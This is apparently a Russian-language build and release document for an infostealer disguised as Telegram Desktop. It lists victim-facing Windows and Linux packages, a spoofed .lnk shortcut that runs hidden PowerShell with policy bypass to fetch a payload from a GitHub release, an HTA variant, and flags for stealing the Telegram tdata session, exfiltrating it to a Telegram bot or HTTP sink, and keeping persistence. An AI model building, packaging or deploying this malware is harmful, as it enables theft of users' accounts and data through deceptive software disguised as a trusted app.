# Артефакты

## Имена

`TELEGRAM_VER` по умолчанию `7.4.7`, сверяется с редиректами
`https://telegram.org/dl/desktop/win64` и `.../linux`.

| Цель | Путь | Назначение |
|------|------|------------|
| `artifact-win` | `dist/artifacts/win/td-portable-win-x64-<ver>.zip` | Портативная сборка для жертвы |
| `artifact-win` | `dist/artifacts/win/td-update-win-x64.exe` | Payload для `.lnk`, отдельный ассет релиза |
| `artifact-win-hta` | `dist/artifacts/win-hta/Обновление Telegram.zip` | HTA-вариант |
| `artifact-lin` | `dist/artifacts/lin/td-setup-linux-x64-<ver>.tar.xz` | Linux-сборка |

`SEND.txt` (ru/en) лежит рядом с артефактом и в архив не входит.

## Содержимое Windows-zip

```
Telegram.exe               GUI-бинарник, метаданные Telegram
Telegram Desktop.lnk       запуск payload через скрытый PowerShell
telegram.ico               резервная иконка
```

`.lnk`: target `%SystemRoot%\System32\WindowsPowerShell\v1.0\powershell.exe`,
аргументы `-w hidden -ep bypass -c "..."`, `WindowStyle=7`,
`Description=Telegram Desktop`, иконка из `%APPDATA%\Telegram Desktop\Telegram.exe`.
Ссылка пиннится к тегу: `https://github.com/thenlaooo/krisa/releases/download/v<REL>/td-update-win-x64.exe`.

## Содержимое Linux-tar

```
Telegram/Telegram          0755, наш бинарник
Telegram/telegram.desktop  0755, Exec через `sh -c` и `%k`
Telegram/icon.png          иконка из winres
```

tar детерминирован: `--owner=0 --group=0 --mtime=@<mtime исходников>`, порядок
фиксирован, сжатие `-J`.

## Бюджеты

exe ≤ 8 МБ, zip/tar ≤ 12 МБ. Превышение — повод урезать, а не «поднять лимит».

## Флаги

| Флаг | Смысл |
|------|-------|
| `-bot`, `-chat` | переопределить получателя (по умолчанию из `-X`) |
| `-pass` | зашифровать данные, внутрь — `krisa-decrypt` и инструкция |
| `-url` | резервный HTTP-sink |
| `-api` | другой Bot API endpoint |
| `-rate` | ограничение отдачи, КиБ/с |
| `-workdir` | конкретный `tdata` или родитель |
| `-local` | не отправлять |
| `-web` / `-all` / `-no-web` | режим web-сбора |
| `-persist` | автозапуск |
| `-keep` | оставить рабочий каталог |
| `-debug` | лог в `%TEMP%` |
| `-hta` | сгенерировать HTA с встроенным payload |

## Релиз

На теге `v*` workflow публикует:

- `td-update-win-x64.exe` + `.sha256`
- `td-portable-win-x64-<ver>.zip`
- `td-setup-linux-x64-<ver>.tar.xz`

Токен и чат не попадают в артефакты: только `-X` при сборке.
